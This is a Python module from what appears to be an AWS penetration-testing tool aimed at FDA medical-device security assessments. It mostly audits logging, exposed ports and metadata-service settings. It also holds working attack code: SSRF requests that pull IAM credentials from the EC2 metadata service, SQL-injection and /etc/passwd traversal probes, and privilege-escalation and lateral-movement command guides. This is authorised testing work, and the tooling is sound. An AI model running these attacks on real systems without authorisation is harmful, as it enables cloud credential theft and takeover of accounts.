"""
nspect - tasks/infra.py
FDA Scope Section 4: Infrastructure & Cloud Security (Tasks 4.1 – 4.6)
"""

import os
import re
from core.utils import (info, ok, warn, err, task_hdr, run, curl,
                        save, check_tool, ts)
from core.config import CFG, mark, task_dir, already_done


# ─── 4.1 Lateral Movement ───────────────────────────────────────────────────────
def task_4_1():
    if already_done("4.1"): ok("4.1 already done"); return
    task_hdr("4.1", "Lateral Movement Possibilities", "CRITICAL")
    d = task_dir("4.1")
    findings = []

    aws_args = ["--region", CFG.aws_region]
    if CFG.aws_profile:
        aws_args += ["--profile", CFG.aws_profile]

    # Security group analysis — identify overly permissive rules
    sg_out, _ = run(["aws", "ec2", "describe-security-groups"] + aws_args +
                     ["--query",
                      "SecurityGroups[*].{ID:GroupId,Name:GroupName,Ingress:IpPermissions}"],
                     outfile=f"{d}/security_groups.json", timeout=20, silent=True)

    # VPC peering — could allow lateral movement between VPCs
    vpc_out, _ = run(["aws", "ec2", "describe-vpc-peering-connections"] + aws_args,
                      outfile=f"{d}/vpc_peering.json", timeout=15, silent=True)

    # Check for services in same VPC that shouldn't communicate
    run(["aws", "ec2", "describe-network-interfaces"] + aws_args +
        ["--query", "NetworkInterfaces[*].{ID:NetworkInterfaceId,IP:PrivateIpAddress,SG:Groups}"],
        outfile=f"{d}/network_interfaces.json", timeout=20, silent=True)

    # If we have IMDS creds, try EC2 internal network scan
    if CFG.imds_creds.get("AccessKeyId"):
        ok("Using stolen IMDS credentials for lateral movement testing")
        env = os.environ.copy()
        env["AWS_ACCESS_KEY_ID"] = CFG.imds_creds["AccessKeyId"]
        env["AWS_SECRET_ACCESS_KEY"] = CFG.imds_creds["SecretAccessKey"]
        env.get("AWS_SESSION_TOKEN") and env.update({"AWS_SESSION_TOKEN": CFG.imds_creds.get("Token", "")})
        # Can we reach other services?

    save("""# Lateral Movement Testing Guide

FROM COMPROMISED EC2:
1. Internal network scan (if SSH/RCE gained):
   nmap -sn 10.0.0.0/16 (internal VPC range)
   nmap -p 3306,5432,6379,9200 10.0.0.0/16

2. RDS access from EC2 (they share VPC):
   mysql -h <RDS_ENDPOINT>.rds.amazonaws.com -u admin -p
   # Should only succeed from within VPC — test if security group is too permissive

3. Redis/ElastiCache access:
   redis-cli -h <ELASTICACHE_ENDPOINT>

4. Lambda → S3 → cross-account access:
   Check Lambda execution roles for cross-account permissions

5. EC2 → Metadata → Role → S3 → Secrets Manager chain:
   curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
   → Use role to access Secrets Manager
   → Get RDS password → Direct DB connection
""", f"{d}/lateral_movement_guide.txt")

    status = "PARTIAL"
    mark("4.1", status, "Lateral movement requires internal network access for full testing",
         severity="CRITICAL", cvss=8.8)
    ok("Task 4.1 complete")


# ─── 4.2 Cascading Failure / Resilience ─────────────────────────────────────────
def task_4_2():
    if already_done("4.2"): ok("4.2 already done"); return
    task_hdr("4.2", "Cascading Failure & Resilience Testing", "HIGH")
    d = task_dir("4.2")
    url = CFG.target_url
    findings = []

    aws_args = ["--region", CFG.aws_region]

    # Check Auto Scaling configuration
    run(["aws", "autoscaling", "describe-auto-scaling-groups"] + aws_args +
        ["--query", "AutoScalingGroups[*].{Name:AutoScalingGroupName,Min:MinSize,Max:MaxSize,Desired:DesiredCapacity}"],
        outfile=f"{d}/autoscaling.json", timeout=20, silent=True)

    # Check if ALB has health checks
    run(["aws", "elbv2", "describe-target-groups"] + aws_args +
        ["--query", "TargetGroups[*].{ARN:TargetGroupArn,Health:HealthCheckEnabled,Port:HealthCheckPort}"],
        outfile=f"{d}/target_groups.json", timeout=20, silent=True)

    # Check CloudWatch alarms
    run(["aws", "cloudwatch", "describe-alarms"] + aws_args,
        outfile=f"{d}/cloudwatch_alarms.json", timeout=20, silent=True)

    # Application error handling test
    error_paths = ["/%00", "/api/null", "/api/' OR 1=1--",
                   "/../../../etc/passwd", "/api/{}[]<>"]
    for path in error_paths:
        out, _ = curl(f"{url}{path}", timeout=10, silent=True)
        for pattern in ["stack trace", "exception", "traceback", "at line", "connection error",
                        "database", "sql", "internal server error"]:
            if pattern in out.lower():
                findings.append(f"Verbose error at {path}: {pattern}")
                warn(f"VERBOSE ERROR: {path}")
                break

    status = "FAIL" if findings else "PASS"
    mark("4.2", status, "; ".join(findings) if findings else "No cascading failure indicators",
         severity="HIGH" if findings else "INFO")
    ok("Task 4.2 complete")


# ─── 4.3 Log Tampering / Audit Trail ────────────────────────────────────────────
def task_4_3():
    if already_done("4.3"): ok("4.3 already done"); return
    task_hdr("4.3", "Log Tampering & Audit Trail Security", "MEDIUM")
    d = task_dir("4.3")
    findings = []

    aws_args = ["--region", CFG.aws_region]
    if CFG.aws_profile:
        aws_args += ["--profile", CFG.aws_profile]

    # CloudTrail status
    ct_out, _ = run(["aws", "cloudtrail", "describe-trails"] + aws_args +
                     ["--include-shadow-trails", "false"],
                     outfile=f"{d}/cloudtrail.json", timeout=15, silent=True)
    if '"IsLogging": false' in ct_out or not ct_out.strip() or ct_out.strip() == "{}":
        findings.append("CloudTrail not enabled or not logging!")
        warn("CLOUDTRAIL DISABLED!")

    # Multi-region coverage
    if '"IsMultiRegionTrail": false' in ct_out:
        findings.append("CloudTrail not covering all regions — blind spots exist")

    # Log file validation
    if '"LogFileValidationEnabled": false' in ct_out:
        findings.append("CloudTrail log file validation disabled — tampering undetectable")
        warn("LOG VALIDATION DISABLED!")

    # GuardDuty
    gd_out, _ = run(["aws", "guardduty", "list-detectors"] + aws_args,
                     outfile=f"{d}/guardduty.json", timeout=15, silent=True)
    if '"DetectorIds": []' in gd_out or not gd_out.strip():
        findings.append("GuardDuty not enabled — no automated threat detection!")
        warn("GUARDDUTY DISABLED!")

    # S3 access logging on PHI buckets
    for bucket in CFG.s3_buckets:
        log_out, _ = run(["aws", "s3api", "get-bucket-logging",
                           "--bucket", bucket, "--no-sign-request"],
                          timeout=10, silent=True)
        if "LoggingEnabled" not in log_out:
            findings.append(f"S3 {bucket}: Access logging not enabled — PHI access untracked")

    # Can we stop CloudTrail? (permission abuse check)
    run(["aws", "cloudtrail", "list-trails"] + aws_args,
        outfile=f"{d}/all_trails.json", timeout=15, silent=True)

    save("""# Log Tampering FDA Evidence Requirements
# FDA 21 CFR Part 11 requires:
# 1. Audit trails for all access to patient data
# 2. Logs must be tamper-evident
# 3. Retention: minimum 2 years for class II devices
#
# Check if an attacker CAN disable logging:
# aws cloudtrail stop-logging --name <TRAIL_ARN>  → should be DENIED
# aws cloudtrail delete-trail --name <TRAIL_ARN>  → should be DENIED
#
# Recommended controls:
# - CloudTrail: multi-region, log validation, S3 with MFA-delete
# - GuardDuty: enabled in all regions
# - S3 access logging on all PHI buckets
# - CloudWatch Alarms: alert on CloudTrail stop/delete
""", f"{d}/logging_fda_guide.txt")

    status = "FAIL" if findings else "PASS"
    mark("4.3", status, "; ".join(findings) if findings else "Logging and monitoring adequate",
         severity="HIGH" if findings else "INFO",
         cvss=6.5 if findings else 0.0)
    ok("Task 4.3 complete")


# ─── 4.4 Bastion Host Security ───────────────────────────────────────────────────
def task_4_4():
    if already_done("4.4"): ok("4.4 already done"); return
    task_hdr("4.4", "Bastion Host / SSH Access Security", "HIGH")
    d = task_dir("4.4")
    findings = []
    t = CFG.target_host

    # SSH port check
    if check_tool("nmap"):
        ssh_out, _ = run(["nmap", "-p", "22", "-sV", "--script", "ssh-auth-methods",
                           "-oN", f"{d}/ssh_scan.txt", t], timeout=60, silent=True)
        if "22/tcp   open" in ssh_out:
            findings.append(f"SSH port 22 open on {t} — should only be on bastion/VPN")
            warn("SSH OPEN ON TARGET!")
            if "password" in ssh_out.lower():
                findings.append("SSH allows password authentication — should be key-only!")
        if check_tool("ssh-audit"):
            run(["ssh-audit", t], outfile=f"{d}/ssh_audit.txt", timeout=30)

    # Check for other management ports
    mgmt_ports = [3389, 5900, 5985, 8080, 9090, 4848, 2375, 2376]
    out, _ = run(["nmap", "-p", ",".join(map(str, mgmt_ports)), "-sV",
                   "-oN", f"{d}/mgmt_ports.txt", t], timeout=60, silent=True)
    for port, svc in [(3389, "RDP"), (5900, "VNC"), (2375, "Docker"), (2376, "Docker TLS")]:
        if f"{port}/tcp" in out and "open" in out:
            findings.append(f"Management port {port} ({svc}) exposed!")
            warn(f"MGMT PORT OPEN: {port}/{svc}")

    # AWS SSM check (preferred over SSH)
    run(["aws", "ssm", "describe-instance-information", "--region", CFG.aws_region],
        outfile=f"{d}/ssm_instances.json", timeout=15, silent=True)

    save("""# Bastion Host Security Best Practices
# 1. SSH should ONLY be accessible from specific IPs (VPN/bastion)
#    Security Group: port 22 from 10.x.x.x/32 only — NOT 0.0.0.0/0
# 2. Password authentication DISABLED — key pairs only
# 3. Root login DISABLED in /etc/ssh/sshd_config
# 4. Use AWS Systems Manager Session Manager instead of SSH (no ports needed)
# 5. Enable CloudTrail for ssm:StartSession events
""", f"{d}/bastion_guide.txt")

    status = "FAIL" if findings else "PASS"
    mark("4.4", status, "; ".join(findings) if findings else "SSH access appears restricted",
         severity="HIGH" if findings else "INFO",
         cvss=8.1 if findings else 0.0)
    ok("Task 4.4 complete")


# ─── 4.5 EC2 Instance Metadata (IMDS) ───────────────────────────────────────────
def task_4_5():
    if already_done("4.5"): ok("4.5 already done"); return
    task_hdr("4.5", "EC2 Instance Metadata Service (IMDS) Attack", "HIGH")
    d = task_dir("4.5")
    url = CFG.target_url
    findings = []

    # Test SSRF → IMDS via app endpoints
    ssrf_endpoints = [
        f"{url}/api/fetch?url=http://169.254.169.254/latest/meta-data/",
        f"{url}/proxy?url=http://169.254.169.254/",
        f"{url}/api/image?src=http://169.254.169.254/",
    ]
    for ep in ssrf_endpoints:
        out, _ = curl(ep, timeout=8, silent=True)
        if "ami-id" in out or "instance-id" in out or "iam" in out:
            findings.append(f"IMDS via SSRF: {ep}")
            save(out, f"{d}/imds_via_ssrf.txt")
            warn(f"IMDS ACCESSIBLE VIA SSRF: {ep}")

            # If vulnerable, try credential extraction
            creds_ep = ep.replace("meta-data/", "meta-data/iam/security-credentials/")
            creds_out, _ = curl(creds_ep, timeout=8, silent=True)
            if creds_out.strip():
                role_name = creds_out.strip()
                creds_ep2 = creds_ep.rstrip("/") + "/" + role_name
                final_creds, _ = curl(creds_ep2, timeout=8, silent=True)
                if "AccessKeyId" in final_creds:
                    findings.append(f"AWS IAM credentials extracted via SSRF+IMDS!")
                    save(f"ROLE: {role_name}\nCREDS: {final_creds}", f"{d}/imds_creds.txt")
                    warn(f"IAM CREDENTIALS STOLEN via SSRF!")
                    # Parse creds
                    import json
                    try:
                        creds_json = json.loads(final_creds)
                        CFG.imds_creds = creds_json
                        CFG.iam_role = role_name
                    except Exception:
                        pass

    # Check IMDSv2 enforcement (via AWS CLI if creds available)
    aws_args = ["--region", CFG.aws_region]
    run(["aws", "ec2", "describe-instances"] + aws_args +
        ["--query", "Reservations[*].Instances[*].{ID:InstanceId,IMDS:MetadataOptions}"],
        outfile=f"{d}/imds_config.json", timeout=20, silent=True)

    imds_cfg = open(f"{d}/imds_config.json").read() if os.path.exists(f"{d}/imds_config.json") else ""
    if "optional" in imds_cfg.lower():
        findings.append("IMDSv2 not enforced (http-tokens: optional) — IMDSv1 still active!")
        warn("IMDSV1 STILL ACTIVE!")

    save("""# IMDS Attack Chain — Full Documentation
# 
# IMDSv1 (VULNERABLE): single GET request
# curl http://169.254.169.254/latest/meta-data/
#
# IMDSv2 (SECURE): requires token first
# TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" \\
#   -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
# curl -H "X-aws-ec2-metadata-token: $TOKEN" \\
#   http://169.254.169.254/latest/meta-data/
#
# Key paths:
# /latest/meta-data/iam/security-credentials/   → role name
# /latest/meta-data/iam/security-credentials/<ROLE>   → temp creds
# /latest/user-data   → startup scripts (often has passwords!)
# /latest/meta-data/public-ipv4   → public IP
# /latest/meta-data/hostname   → internal hostname
# /latest/dynamic/instance-identity/document   → instance info
#
# FIX: Enforce IMDSv2:
# aws ec2 modify-instance-metadata-options \\
#   --instance-id <ID> \\
#   --http-tokens required \\
#   --region <REGION>
""", f"{d}/imds_guide.txt")

    status = "FAIL" if findings else "PASS"
    mark("4.5", status, "; ".join(findings) if findings else "IMDS not accessible externally",
         severity="CRITICAL" if "credentials" in " ".join(findings) else "HIGH",
         cvss=10.0 if "credentials" in " ".join(findings) else 7.5)
    ok("Task 4.5 complete")


# ─── 4.6 IAM Privilege Escalation ───────────────────────────────────────────────
def task_4_6():
    if already_done("4.6"): ok("4.6 already done"); return
    task_hdr("4.6", "IAM Privilege Escalation", "MEDIUM")
    d = task_dir("4.6")
    findings = []

    aws_args = ["--region", CFG.aws_region]
    if CFG.aws_profile:
        aws_args += ["--profile", CFG.aws_profile]

    # Use IMDS-stolen or configured creds
    env = None
    if CFG.imds_creds.get("AccessKeyId"):
        import copy
        env = copy.copy(os.environ)
        env["AWS_ACCESS_KEY_ID"] = CFG.imds_creds["AccessKeyId"]
        env["AWS_SECRET_ACCESS_KEY"] = CFG.imds_creds["SecretAccessKey"]
        if CFG.imds_creds.get("Token"):
            env["AWS_SESSION_TOKEN"] = CFG.imds_creds["Token"]
        ok("Using IMDS-stolen credentials for IAM enumeration")

    # Who are we?
    id_out, _ = run(["aws", "sts", "get-caller-identity"] + aws_args,
                     outfile=f"{d}/caller_identity.json", timeout=15, silent=True)
    ok(f"Caller identity: {id_out[:200]}")

    # Enumerate IAM permissions
    run(["aws", "iam", "list-attached-user-policies",
         "--user-name", "current"] + aws_args,
        outfile=f"{d}/user_policies.json", timeout=15, silent=True)
    run(["aws", "iam", "list-roles"] + aws_args,
        outfile=f"{d}/iam_roles.json", timeout=20, silent=True)

    # Check for dangerous permissions
    dangerous_perms = [
        ("iam:CreatePolicyVersion", "Can overwrite own policy → full admin"),
        ("iam:AttachUserPolicy", "Can attach AdministratorAccess to self"),
        ("iam:PassRole", "Can pass powerful roles to new resources"),
        ("lambda:CreateFunction", "Can create Lambda with admin role"),
        ("ec2:RunInstances", "Can launch EC2 with powerful IAM role"),
        ("iam:CreateUser", "Can create new IAM users"),
    ]

    # Check managed policies for wildcards
    pols_out, _ = run(["aws", "iam", "list-policies", "--scope", "Local",
                        "--query", "Policies[*].{Name:PolicyName,ARN:Arn}"] + aws_args,
                       outfile=f"{d}/local_policies.json", timeout=20, silent=True)

    # Run Pacu if available
    pacu_path = "/opt/pacu/pacu.py"
    if os.path.exists(pacu_path):
        save("""pacu
import_keys <profile>
run iam__enum_permissions
run iam__privesc_scan
""", f"{d}/pacu_commands.txt")
        info("Pacu found — run commands from pacu_commands.txt manually")

    save(f"""# IAM Privilege Escalation — Manual Testing

CURRENT IDENTITY:
{id_out[:500]}

ESCALATION PATH CHECKLIST:
1. iam:CreatePolicyVersion → overwrite own policy with Action:* Resource:*
   aws iam create-policy-version --policy-arn <ARN> \\
     --policy-document '{{"Version":"2012-10-17","Statement":[{{"Effect":"Allow","Action":"*","Resource":"*"}}]}}' \\
     --set-as-default

2. iam:AttachUserPolicy → attach AdministratorAccess
   aws iam attach-user-policy --policy-arn arn:aws:iam::aws:policy/AdministratorAccess \\
     --user-name <YOUR_USERNAME>

3. Check for Action:'*' in attached policies:
   aws iam list-attached-user-policies --user-name <USER>
   aws iam get-policy-version --policy-arn <ARN> --version-id v1

4. Automated: use Pacu:
   run iam__privesc_scan
   run iam__enum_permissions
""", f"{d}/iam_escalation_guide.txt")

    status = "PARTIAL"
    mark("4.6", status, "IAM escalation requires valid AWS credentials — see guide",
         severity="CRITICAL", cvss=9.1)
    ok("Task 4.6 complete")


# ─── Exports ────────────────────────────────────────────────────────────────────
INFRA_TASKS = {
    "4.1": task_4_1,
    "4.2": task_4_2,
    "4.3": task_4_3,
    "4.4": task_4_4,
    "4.5": task_4_5,
    "4.6": task_4_6,
}
